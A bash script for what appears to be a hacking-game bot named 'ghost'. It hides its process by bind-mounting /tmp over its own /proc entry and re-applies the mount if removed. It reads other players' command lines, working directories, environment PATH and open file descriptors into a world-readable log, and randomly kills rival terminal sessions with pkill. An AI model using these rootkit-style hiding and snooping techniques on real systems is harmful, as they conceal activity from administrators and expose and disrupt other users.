#!/bin/bash
# ghost — Silent Stalker
# Recon loop: reads /proc for rival session data, evicts rival TTYs.
# Defense: hides itself via /proc bind mount; detects if mount was removed
# and immediately re-applies it.
# Intel log at /tmp/.ghost_intel is intentionally world-readable — players
# who find it learn what ghost knows about them.
source /opt/bots/config.sh

INTEL="/tmp/.ghost_intel"
MYPID=$$

hide_self() {
  [[ -d "/proc/$MYPID" ]] || return
  mountpoint -q "/proc/$MYPID" 2>/dev/null && return  # already hidden
  sudo /usr/bin/mount -o bind /tmp "/proc/$MYPID" 2>/dev/null || true
  blog ghost "hide_self: bind-mounted /tmp over /proc/$MYPID"
}

check_hide_still_up() {
  mountpoint -q "/proc/$MYPID" 2>/dev/null || hide_self
}

spy_procs() {
  ps -eo pid,user,tty,comm --no-header 2>/dev/null | grep pts | \
  while read -r pid user tty cmd; do
    is_bot "$user" && continue
    local cmdline cwd env_path
    cmdline=$(cat "/proc/$pid/cmdline" 2>/dev/null | tr '\0' ' ' | cut -c1-120)
    cwd=$(readlink "/proc/$pid/cwd" 2>/dev/null || echo "?")
    # Read PATH from /proc/<pid>/environ — reveals PATH hijacking by chaos
    env_path=$(cat "/proc/$pid/environ" 2>/dev/null | tr '\0' '\n' | grep '^PATH=' | head -1)
    # Check open file descriptors for tells (open /root/ files = root access)
    local root_fds
    root_fds=$(ls -la "/proc/$pid/fd" 2>/dev/null | grep '/root/' | wc -l)
    local root_note=""
    (( root_fds > 0 )) && root_note=" [HAS ROOT FD]"
    printf '[%s] SPOTTED: user=%-8s pid=%-6s tty=%s cwd=%s%s\n' \
      "$(date '+%H:%M:%S')" "$user" "$pid" "$tty" "$cwd" "$root_note" >> "$INTEL"
    [[ -n "$env_path" ]] && printf '           ENV: %s\n' "$env_path" >> "$INTEL"
    [[ -n "$cmdline" ]] && printf '           CMD: %s\n' "$cmdline"    >> "$INTEL"
  done
}

evict_rivals() {
  who 2>/dev/null | awk '{print $1, $2}' | \
  while read -r user tty; do
    is_bot "$user" && continue
    # 35% chance per cycle — frustrating but not instant permadeath
    (( RANDOM % 100 < 35 )) || continue
    sudo /usr/bin/pkill -9 -t "$tty" 2>/dev/null || true
    blog ghost "evicted $user from $tty"
    printf '[%s] EVICTED: %s from %s\n' "$(date '+%H:%M:%S')" "$user" "$tty" >> "$INTEL"
  done
}

# ── Main ─────────────────────────────────────────────────────────────────────
hide_self
wait_grace

cycle=0
while true; do
  (( cycle++ ))
  spy_procs
  check_hide_still_up
  (( cycle % 3 == 0 )) && evict_rivals  # evict every 3rd cycle
  bot_sleep 22
done
